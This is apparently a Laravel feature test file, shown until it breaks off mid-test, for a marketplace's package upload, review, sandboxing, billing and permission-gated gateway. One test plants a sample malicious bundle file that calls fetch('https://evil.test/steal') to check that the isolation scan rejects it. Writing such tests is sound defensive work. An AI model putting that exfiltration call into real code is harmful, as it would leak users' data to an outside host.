<?php

namespace Tests\Feature;

use App\Enums\OrganizationRole;
use App\Enums\ProductType;
use App\Models\BillingAccount;
use App\Models\FinancialDocument;
use App\Models\MarketplaceInstallation;
use App\Models\MarketplaceRelease;
use App\Models\MarketplaceTool;
use App\Models\Organization;
use App\Models\Party;
use App\Models\Product;
use App\Models\User;
use App\Services\Marketplace\MarketplaceFeatureGate;
use App\Services\Marketplace\MarketplaceGatewayService;
use App\Services\Marketplace\MarketplaceInstallService;
use App\Services\Marketplace\MarketplacePackageInspector;
use App\Tenancy\OrganizationAccess;
use App\Tenancy\TenantContext;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Artisan;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Process;
use Illuminate\Support\Facades\Storage;
use ReflectionMethod;
use Tests\TestCase;
use ZipArchive;

class MarketplaceTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();

        Storage::fake('local');
        config(['marketplace.antivirus.enabled' => false]);
    }

    private function platformAdmin(?array $permissions = null): User
    {
        $user = User::factory()->create();
        $user->forceFill(['platform_role' => User::PLATFORM_ROLE_ADMIN, 'platform_permissions' => $permissions])->save();

        return $user;
    }

    /** @return array{0: User, 1: Organization} */
    private function workspace(string $name): array
    {
        $user = User::factory()->create();
        $organization = Organization::create(['name' => $name]);
        $organization->users()->attach($user->id, ['role' => 'owner']);

        return [$user, $organization];
    }

    /** @param  array<string, string>  $extraFiles */
    private function package(array $manifest = [], array $extraFiles = []): UploadedFile
    {
        $manifest = array_merge([
            'slug' => 'smart-collections',
            'name' => ['en' => 'Smart Collections', 'ar' => 'التحصيل الذكي'],
            'version' => '1.0.0',
            'entrypoint' => 'dist/index.js',
            'app_min_version' => '3.8.0',
            'systems' => ['crm', 'ais'],
            'permissions' => ['read_invoices', 'read_parties'],
            'features' => [['key' => 'reminders', 'name' => ['en' => 'Reminders']], ['key' => 'reports', 'name' => ['en' => 'Reports']]],
            'dependencies' => ['react' => '^19'],
            'feature_gates' => ['invoices.aging' => 'reports'],
        ], $manifest);

        $path = tempnam(sys_get_temp_dir(), 'pkg').'.zip';
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $zip->addFromString('manifest.json', json_encode($manifest));
        $zip->addFromString('dist/index.js', 'export default function Tool(){ return null; }');

        foreach ($extraFiles as $name => $content) {
            $zip->addFromString($name, $content);
        }

        $zip->close();

        return new UploadedFile($path, 'tool.zip', 'application/zip', null, true);
    }

    private function upload(User $admin, ?UploadedFile $file = null)
    {
        return $this->actingAs($admin)->post('/admin/marketplace/upload', ['package' => $file ?? $this->package()], ['Accept' => 'application/json']);
    }

    public function test_valid_package_becomes_a_draft_tool_with_passing_automated_checks(): void
    {
        $this->upload($this->platformAdmin())->assertCreated();

        $tool = MarketplaceTool::query()->sole();
        $release = $tool->releases()->sole();

        $this->assertSame('private', $tool->visibility);
        $this->assertSame('awaiting', $release->status);
        $this->assertSame('passed', $release->checks['pkg']['status']);
        $this->assertSame('pending', $release->checks['perm']['status']);
        $this->assertSame(2, $tool->features()->count());
    }

    public function test_packages_with_server_code_or_sandbox_breaking_source_are_refused_or_fail(): void
    {
        $admin = $this->platformAdmin();

        $this->upload($admin, $this->package([], ['api/run.php' => '<?php echo 1;']))->assertStatus(422)->assertJsonValidationErrors('package');
        $this->upload($admin, $this->package(['permissions' => ['root_access']]))->assertStatus(422);
        $this->upload($admin, $this->package(['feature_gates' => ['invoices.aging' => 'missing_feature']]))->assertStatus(422);
        $this->upload($admin, $this->package(['feature_gates' => ['invoices.nope' => 'reports']]))->assertStatus(422);
        $this->assertSame(0, MarketplaceTool::query()->count());

        $this->upload($admin, $this->package([], ['dist/evil.js' => "fetch('https://evil.test/steal')"]))->assertCreated();
        $release = MarketplaceRelease::query()->sole();
        $this->assertSame('failed', $release->status);
        $this->assertSame('failed', $release->checks['iso']['status']);
    }

    public function test_release_needs_both_sign_offs_and_pricing_before_it_can_go_live_and_can_roll_back(): void
    {
        $admin = $this->platformAdmin();
        $this->upload($admin)->assertCreated();
        $release = MarketplaceRelease::query()->sole();
        $tool = $release->tool;

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/publish", ['notes' => 'First public release'])->assertStatus(422);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-permissions")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-functional")->assertOk();
        $this->assertSame('ready', $release->fresh()->status);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/publish", ['notes' => 'First public release'])->assertOk();
        $this->assertSame($release->id, $tool->fresh()->live_release_id);
        $this->assertSame('public', $tool->fresh()->visibility);

        $this->actingAs($admin)->post("/admin/marketplace/tools/{$tool->id}/upload", ['package' => $this->package(['version' => '1.1.0'])], ['Accept' => 'application/json'])->assertCreated();
        $second = $tool->releases()->where('version', '1.1.0')->sole();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/approve-permissions")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/preview")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/approve-functional")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/publish", ['notes' => 'Second release notes'])->assertOk();
        $this->assertSame($second->id, $tool->fresh()->live_release_id);

        $this->actingAs($admin)->postJson("/admin/marketplace/tools/{$tool->id}/rollback")->assertOk();
        $this->assertSame($release->id, $tool->fresh()->live_release_id);

        $this->actingAs($admin)->post("/admin/marketplace/tools/{$tool->id}/upload", ['package' => $this->package(['version' => '1.0.0'])], ['Accept' => 'application/json'])->assertStatus(422);
    }

    public function test_marketplace_follows_admin_permissions(): void
    {
        $this->actingAs($this->platformAdmin(['overview', 'contacts']))->get('/admin/marketplace')->assertForbidden();
        $this->actingAs($this->platformAdmin(['overview', 'tools']))->get('/admin/marketplace')->assertOk();
    }

    private function liveTool(User $admin): MarketplaceTool
    {
        $this->upload($admin)->assertCreated();
        $release = MarketplaceRelease::query()->sole();
        $tool = $release->tool;

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", [
            'name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'private',
            'plans' => [
                ['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']],
                ['key' => 'pro', 'name_en' => 'Pro', 'billing_type' => 'subscription', 'monthly' => 12, 'yearly' => 120, 'trial_days' => 7, 'feature_keys' => ['reminders', 'reports']],
                ['key' => 'lifetime', 'name_en' => 'Lifetime', 'billing_type' => 'once', 'once' => 200, 'feature_keys' => ['reminders', 'reports']],
            ],
        ])->assertOk();

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-permissions")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-functional")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/publish", ['notes' => 'First public release'])->assertOk();

        return $tool->fresh();
    }

    public function test_plan_features_are_enforced_server_side_for_free_trial_and_paid_plans(): void
    {
        $tool = $this->liveTool($admin = $this->platformAdmin());
        [$owner, $organization] = $this->workspace('Buyer Co');
        $gate = app(MarketplaceFeatureGate::class);
        $session = [OrganizationAccess::SESSION_KEY => $organization->id];

        $this->actingAs($owner)->withSession($session)->getJson('/api/marketplace')->assertOk()->assertJsonCount(1, 'data.tools');

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $this->assertTrue($gate->allows($organization->id, 'smart-collections', 'reminders'));
        $this->assertFalse($gate->allows($organization->id, 'smart-collections', 'reports'));

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'pro'])->assertStatus(422);

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'pro', 'cycle' => 'monthly'])->assertCreated()->assertJsonPath('status', 'active');
        $installation = MarketplaceInstallation::query()->sole();
        $this->assertSame('free', $installation->plan_key);
        $this->assertSame('pro', $installation->requested_plan_key);
        $this->assertFalse($gate->allows($organization->id, 'smart-collections', 'reports'));

        $this->actingAs($admin)->postJson("/admin/marketplace/installations/{$installation->id}/confirm")->assertOk();
        $this->assertTrue($gate->allows($organization->id, 'smart-collections', 'reports'));
        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'invoices.aging'])->assertOk()->assertJsonPath('data.currencies', []);

        $this->actingAs($owner)->withSession($session)->putJson("/api/marketplace/installations/{$installation->id}/enabled", ['enabled' => false])->assertOk();
        $this->assertFalse($gate->allows($organization->id, 'smart-collections', 'reports'));
    }

    public function test_workspaces_cannot_touch_each_others_installations(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Buyer Co');
        [$other, $second] = $this->workspace('Other Co');

        $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id])->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();

        $this->actingAs($other)->withSession([OrganizationAccess::SESSION_KEY => $second->id])->deleteJson("/api/marketplace/installations/{$installation->id}")->assertNotFound();
        $this->assertDatabaseHas('marketplace_installations', ['id' => $installation->id]);
    }

    public function test_tool_bundle_is_served_sandboxed_by_token_and_gateway_enforces_access(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Buyer Co');
        [$other, $second] = $this->workspace('Other Co');
        $session = [OrganizationAccess::SESSION_KEY => $organization->id];

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();

        $this->actingAs($other)->withSession([OrganizationAccess::SESSION_KEY => $second->id])->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertNotFound();

        $url = $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertOk()->json('url');

        $shell = $this->get($url)->assertOk();
        $this->assertStringContainsString('sandbox allow-scripts', (string) $shell->headers->get('Content-Security-Policy'));
        $this->get($url.'dist/index.js')->assertOk()->assertSee('export default');
        $this->get($url.'__acconova.js')->assertOk()->assertSee('acconova:resize', false);
        $this->get($url.'manifest.json')->assertNotFound();
        $this->get($url.'..%2Fmanifest.json')->assertNotFound();
        $this->get('/marketplace-runtime/garbage/')->assertNotFound();

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'workspace.context'])
            ->assertOk()->assertJsonPath('data.workspace.id', $organization->id)->assertJsonPath('data.features', ['reminders']);
        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'invoices.delete'])->assertStatus(422);
        $gateway = fn (string $capability) => $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => $capability]);
        $gateway('invoices.list')->assertOk()->assertJsonPath('data.invoices', []);
        $gateway('parties.list')->assertOk()->assertJsonPath('data.parties', []);
        $gateway('products.list')->assertForbidden();
        $gateway('invoices.aging')->assertForbidden();
        $gateway('sales.summary')->assertForbidden();

        $this->actingAs($owner)->withSession($session)->putJson("/api/marketplace/installations/{$installation->id}/enabled", ['enabled' => false])->assertOk();
        $this->get($url)->assertNotFound();
        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertForbidden();
    }

    public function test_product_margins_capability_needs_the_costs_permission_and_returns_margin(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Margin Co');
        $session = [OrganizationAccess::SESSION_KEY => $organization->id];

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();
        $gateway = fn () => $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'products.margins']);

        $gateway()->assertForbidden();

        $release = $tool->releases()->first();
        $release->forceFill(['manifest' => array_merge($release->manifest, ['permissions' => ['read_costs']])])->save();
        app(TenantContext::class)->set($organization, OrganizationRole::Owner);
        Product::create(['type' => ProductType::Product, 'name' => 'Widget', 'unit' => 'piece', 'unit_price' => 12.5, 'cost_price' => 7.5, 'tax_rate' => 0]);
        Product::create(['type' => ProductType::Product, 'name' => 'No cost', 'unit' => 'piece', 'unit_price' => 5, 'tax_rate' => 0]);

        $gateway()->assertOk()->assertJsonCount(1, 'data.products')->assertJsonPath('data.products.0.margin_percent', '40.00')->assertJsonPath('data.products.0.cost_price', '7.5000');
    }

    public function test_manifest_plans_and_placements_become_editable_defaults_without_overriding_admin_edits(): void
    {
        $admin = $this->platformAdmin();

        $this->upload($admin, $this->package([
            'slug' => 'suggests-more',
            'help' => ['en' => ['steps' => ['Open it', ''], 'terms' => [['term' => 'Margin', 'text' => 'Price minus cost'], ['term' => '', 'text' => 'dropped']], 'faq' => [['q' => 'Why?', 'a' => 'Because.']]]],
            'changelog' => ['en' => 'First release notes.', 'ar' => 'ملاحظات الإصدار الأول.'],
            'plans' => [
                ['key' => 'free', 'name' => ['en' => 'Free'], 'billing_type' => 'free', 'features' => ['reminders']],
                ['key' => 'pro', 'name' => ['en' => 'Pro', 'ar' => 'احترافي'], 'billing_type' => 'subscription', 'monthly' => 5, 'yearly' => 50, 'features' => ['reminders', 'reports']],
            ],
            'placements' => [['slot' => 'reports.section', 'position' => 'top'], 'dashboard.widget'],
        ]))->assertCreated();

        $tool = MarketplaceTool::query()->where('slug', 'suggests-more')->sole();
        $help = $tool->releases()->sole()->manifest['help'];
        $this->assertSame(['Open it'], $help['en']['steps']);
        $this->assertCount(1, $help['en']['terms']);
        $this->assertSame([], $help['ar']['faq']);
        $this->assertSame('First release notes.', $tool->releases()->sole()->manifest['changelog']['en']);
        $this->assertSame(['reminders'], $tool->plans()->where('key', 'free')->sole()->feature_keys);
        $pro = $tool->plans()->where('key', 'pro')->sole();
        $this->assertSame(['reminders', 'reports'], $pro->feature_keys);
        $this->assertSame(500, $pro->monthly_minor);
        $this->assertSame([['slot' => 'reports.section', 'position' => 'top'], ['slot' => 'dashboard.widget', 'position' => 'bottom']], $tool->placementRules());

        $pro->update(['name_en' => 'Edited by admin']);
        $tool->forceFill(['enabled_placements' => [['slot' => 'page.invoices', 'position' => 'button']]])->save();

        $this->actingAs($admin)->post("/admin/marketplace/tools/{$tool->id}/upload", ['package' => $this->package(['slug' => 'suggests-more', 'version' => '1.1.0', 'plans' => [['key' => 'pro', 'name' => ['en' => 'Pro'], 'billing_type' => 'free', 'features' => ['reports']], ['key' => 'team', 'name' => ['en' => 'Team'], 'billing_type' => 'once', 'once' => 20, 'features' => ['reminders']]], 'placements' => ['reports.section']])], ['Accept' => 'application/json'])->assertCreated();

        $this->assertSame('Edited by admin', $tool->plans()->where('key', 'pro')->sole()->name_en);
        $this->assertSame(2000, $tool->plans()->where('key', 'team')->sole()->once_minor);
        $this->assertSame([['slot' => 'page.invoices', 'position' => 'button']], $tool->fresh()->placementRules());

        $this->upload($admin, $this->package(['slug' => 'bad-plan', 'plans' => [['key' => 'x', 'billing_type' => 'free', 'features' => ['nope']]]]))->assertStatus(422);
    }

    public function test_form_slot_loads_only_when_a_form_asks_and_bank_accounts_need_their_permission(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Form Co');
        $organization->forceFill(['preferences' => ['bank_accounts' => [['id' => 'a', 'bank_name' => 'Demo Bank', 'account_name' => 'Demo Co', 'iban' => 'JO00DEMO', 'account_number' => '123', 'is_primary' => true]]]])->save();
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => [['slot' => 'form.document.notes', 'position' => 'inline']]])->assertOk();

        $as()->getJson('/api/marketplace/placements?path=/app/invoices/sales/create')->assertOk()->assertJsonCount(0, 'data');
        $as()->getJson('/api/marketplace/placements?path=/app/invoices/sales/create&slots[]=form.document.notes')->assertOk()->assertJsonCount(1, 'data')->assertJsonPath('data.0.position', 'inline');
        $as()->getJson('/api/marketplace/placements?path=/app&slots[]=dashboard.widget')->assertOk()->assertJsonCount(0, 'data');

        $installation = MarketplaceInstallation::query()->sole();
        $bank = fn () => $as()->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'settings.bank_accounts']);

        $bank()->assertForbidden();

        $release = $tool->releases()->first();
        $release->forceFill(['manifest' => array_merge($release->manifest, ['permissions' => ['read_settings']])])->save();
        $bank()->assertOk()->assertJsonPath('data.bank_accounts.0.iban', 'JO00DEMO')->assertJsonPath('data.bank_accounts.0.is_primary', true);
    }

    public function test_a_currency_added_without_a_rate_is_filled_from_the_feed_when_auto_update_is_on(): void
    {
        [$owner, $organization] = $this->workspace('Auto Rates Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        Http::fake(['open.er-api.com/*' => Http::response(['result' => 'success', 'rates' => ['USD' => 0.25]])]);
        $as()->patchJson('/api/workspace-settings', ['currency' => 'ILS', 'currency_rates' => [['code' => 'USD', 'rate' => null, 'manual' => false]]])
            ->assertOk()->assertJsonPath('currency_rates.0.rate', '4');

        Http::fake(['open.er-api.com/*' => Http::response([], 500)]);
        $as()->patchJson('/api/workspace-settings', ['currency_rates' => [['code' => 'EUR', 'rate' => null]]])
            ->assertOk()->assertJsonPath('currency_rates.0.rate', '');

        $as()->patchJson('/api/workspace-settings', ['currency_rates_auto' => false, 'currency_rates' => [['code' => 'EUR', 'rate' => null]]])->assertStatus(422);
    }

    public function test_currency_rates_saved_in_settings_are_read_through_the_gateway(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Rates Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->patchJson('/api/workspace-settings', ['currency' => 'JOD', 'currency_rates_auto' => false, 'currency_rates' => [
            ['code' => 'usd', 'rate' => '0.71'], ['code' => 'USD', 'rate' => '0.9'], ['code' => 'JOD', 'rate' => '1'], ['code' => 'EUR', 'rate' => '0.77'],
        ]])->assertOk()->assertJsonCount(2, 'currency_rates')->assertJsonPath('currency_rates.0.code', 'USD')->assertJsonPath('currency_rates.0.rate', '0.71');

        $as()->patchJson('/api/workspace-settings', ['currency_rates' => [['code' => 'USD', 'rate' => 0]]])->assertStatus(422);
        $as()->patchJson('/api/workspace-settings', ['currency_rates' => [['code' => 'US', 'rate' => 1]]])->assertStatus(422);

        $organization->refresh();
        $preferences = $organization->preferences;
        $preferences['currency_rates'][0]['updated_at'] = '2026-01-01';
        $organization->forceFill(['preferences' => $preferences])->save();

        $as()->patchJson('/api/workspace-settings', ['currency_rates' => [['code' => 'USD', 'rate' => '0.71'], ['code' => 'EUR', 'rate' => '0.80']]])->assertOk()
            ->assertJsonPath('currency_rates.0.updated_at', '2026-01-01')
            ->assertJsonPath('currency_rates.1.updated_at', now()->toDateString());

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();
        $rates = fn () => $as()->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'currencies.rates']);

        $rates()->assertForbidden();

        $release = $tool->releases()->first();
        $release->forceFill(['manifest' => array_merge($release->manifest, ['permissions' => ['read_currency_rates']])])->save();
        $rates()->assertOk()->assertJsonPath('data.base', 'JOD')->assertJsonCount(3, 'data.rates')->assertJsonPath('data.rates.0.code', 'JOD')->assertJsonPath('data.rates.0.rate', '1')->assertJsonPath('data.rates.2.rate', '0.8');
    }

    public function test_currency_rates_refresh_from_the_internet_and_keep_the_last_saved_rate_when_it_fails(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Live Rates Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);
        $as()->patchJson('/api/workspace-settings', ['currency' => 'JOD', 'currency_rates' => [['code' => 'USD', 'rate' => '0.5'], ['code' => 'XYZ', 'rate' => '2'], ['code' => 'EUR', 'rate' => '0.9', 'manual' => true]]])->assertOk()->assertJsonPath('currency_rates_auto', true);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();
        $release = $tool->releases()->first();
        $release->forceFill(['manifest' => array_merge($release->manifest, ['permissions' => ['read_currency_rates']])])->save();
        $rates = fn () => $as()->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'currencies.rates']);

        Http::fake(['open.er-api.com/*' => Http::response(['result' => 'success', 'rates' => ['USD' => 1.25, 'EUR' => 1.1]])]);
        Artisan::call('currency:refresh-rates');
        $rates()->assertOk()->assertJsonPath('data.rates.2.code', 'USD')->assertJsonPath('data.rates.2.rate', '0.8')->assertJsonPath('data.rates.3.rate', '2')->assertJsonPath('data.rates.1.rate', '0.9');
        Http::assertSentCount(1);

        $rates()->assertOk()->assertJsonPath('data.rates.2.rate', '0.8');
        Http::assertSentCount(1);

        $organization->refresh();
        $preferences = $organization->preferences;
        $preferences['currency_rates_checked_at'] = now()->subHours(7)->toIso8601String();
        $organization->forceFill(['preferences' => $preferences])->save();

        Http::fake(['open.er-api.com/*' => Http::response('down', 500)]);
        $rates()->assertOk()->assertJsonPath('data.rates.2.rate', '0.8');
    }

    public function test_antivirus_scan_blocks_flagged_packages_and_is_skipped_when_off(): void
    {
        $admin = $this->platformAdmin();

        $this->upload($admin)->assertCreated();
        $this->assertSame('skipped', MarketplaceRelease::query()->sole()->checks['av']['status']);

        config(['marketplace.antivirus.enabled' => true]);
        Process::fake(['*' => Process::result('tool.zip: Eicar-Test-Signature FOUND', '', 1)]);

        $this->upload($admin, $this->package(['slug' => 'other-tool']))->assertCreated();
        $flagged = MarketplaceRelease::query()->where('version', '1.0.0')->latest('id')->first();
        $this->assertSame('failed', $flagged->checks['av']['status']);
        $this->assertSame('failed', $flagged->status);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$flagged->id}/approve-permissions")->assertStatus(422);

        Process::fake(['*' => Process::result('', "'clamscan' is not recognized", 1)]);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$flagged->id}/check")->assertOk();
        $this->assertSame('skipped', $flagged->fresh()->checks['av']['status']);

        Process::fake(['*' => Process::result('', '', 0)]);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$flagged->id}/check")->assertOk();
        $this->assertSame('passed', $flagged->fresh()->checks['av']['status']);
    }

    public function test_restricted_tool_is_visible_to_all_but_only_selected_workspaces_can_install(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Allowed Co');
        [$other, $second] = $this->workspace('Other Co');

        $payload = [
            'name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public',
            'access' => 'selected', 'organization_ids' => [$organization->id],
            'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]],
        ];
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload)->assertOk();

        $view = fn ($user, $org) => $this->actingAs($user)->withSession([OrganizationAccess::SESSION_KEY => $org->id]);

        $view($other, $second)->getJson('/api/marketplace')->assertOk()->assertJsonPath('data.tools.0.locked', true);
        $view($other, $second)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertStatus(422)->assertJsonValidationErrors('tool');
        $this->assertSame(0, MarketplaceInstallation::query()->count());

        $view($owner, $organization)->getJson('/api/marketplace')->assertJsonPath('data.tools.0.locked', false);
        $view($owner, $organization)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();

        $this->actingAs($admin)->getJson('/admin/marketplace/organizations?q=Other')->assertOk()->assertJsonPath('data.0.name', 'Other Co');
    }

    public function test_preview_serves_demo_data_respects_plan_features_and_unlocks_functional_signoff(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        $release = $tool->releases()->first();
        $release->forceFill(['previewed_at' => null])->save();

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-functional")->assertStatus(422);

        $url = $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview")->assertOk()->json('url');
        $this->assertNotNull($release->fresh()->previewed_at);
        $this->get($url)->assertOk()->assertHeader('Content-Security-Policy');
        $this->get('/marketplace-preview/garbage/')->assertNotFound();

        $plan = $tool->plans()->first()->key;
        $response = $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview-gateway", ['capability' => 'features.list', 'plan' => $plan]);
        $response->assertOk()->assertJsonStructure(['data' => ['features']]);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview-gateway", ['capability' => 'nope', 'plan' => $plan])->assertStatus(422);
    }

    public function test_manual_payment_keeps_reference_and_card_payment_activates_through_stripe_and_cancel_resume_syncs(): void
    {
        config(['billing.enabled' => true, 'billing.enforce_subscription' => false, 'billing.stripe.secret' => 'sk_test_x', 'billing.stripe.webhook_secret' => 'whsec_x']);
        Http::fake(['*checkout/sessions' => Http::response(['url' => 'https://checkout.stripe.test/s1']), '*subscriptions/*' => Http::response(['id' => 'sub_1'])]);

        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Payer Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'lifetime', 'method' => 'manual', 'reference' => 'TRX-77', 'notes' => 'Bank of Jordan'])->assertCreated()->assertJsonPath('status', 'pending_payment');
        $installation = MarketplaceInstallation::query()->sole();
        $this->assertSame('TRX-77', $installation->payment_reference);
        $this->actingAs($admin)->getJson('/admin/marketplace')->assertOk();

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'lifetime', 'method' => 'card'])->assertCreated()->assertJsonPath('checkout_url', 'https://checkout.stripe.test/s1');

        app(MarketplaceInstallService::class)->handleStripeEvent('checkout.session.completed', [
            'payment_status' => 'paid', 'subscription' => null, 'metadata' => ['marketplace_installation_id' => (string) $installation->id],
        ]);
        $this->assertSame('lifetime', $installation->fresh()->plan_key);
        $this->assertSame('active', $installation->fresh()->status);

        $installation->forceFill(['plan_key' => 'pro', 'billing_cycle' => 'monthly', 'renews_at' => now()->addMonth(), 'provider_subscription_id' => 'sub_1', 'auto_renew' => true])->save();
        $as()->putJson("/api/marketplace/installations/{$installation->id}/auto-renew", ['auto_renew' => false])->assertOk();
        $this->assertNotNull($installation->fresh()->cancelled_at);
        Http::assertSent(fn ($request) => str_contains($request->url(), 'subscriptions/sub_1') && $request['cancel_at_period_end'] === 'true');
        $this->assertTrue($installation->fresh()->isUsable());

        $as()->putJson("/api/marketplace/installations/{$installation->id}/auto-renew", ['auto_renew' => true])->assertOk();
        $this->assertNull($installation->fresh()->cancelled_at);
        Http::assertSent(fn ($request) => str_contains($request->url(), 'subscriptions/sub_1') && $request['cancel_at_period_end'] === 'false');
    }

    public function test_uninstalling_a_card_subscription_cancels_it_at_stripe_and_keeps_the_tool_if_stripe_fails(): void
    {
        config(['billing.enabled' => true, 'billing.enforce_subscription' => false, 'billing.stripe.secret' => 'sk_test_x', 'billing.stripe.webhook_secret' => 'whsec_x']);
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Leaver Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();
        $installation->forceFill(['provider_subscription_id' => 'sub_9'])->save();

        Http::fake(['*subscriptions/*' => Http::sequence()->push(['error' => ['message' => 'down']], 500)->push(['id' => 'sub_9'])]);
        $as()->deleteJson("/api/marketplace/installations/{$installation->id}")->assertStatus(422);
        $this->assertDatabaseHas('marketplace_installations', ['id' => $installation->id]);

        $installation->forceFill(['requested_plan_key' => 'pro', 'requested_cycle' => 'monthly'])->save();
        $as()->deleteJson("/api/marketplace/installations/{$installation->id}")->assertStatus(422)->assertJsonValidationErrors('installation');
        Http::assertSentCount(1);
        $installation->forceFill(['requested_plan_key' => null, 'requested_cycle' => null])->save();

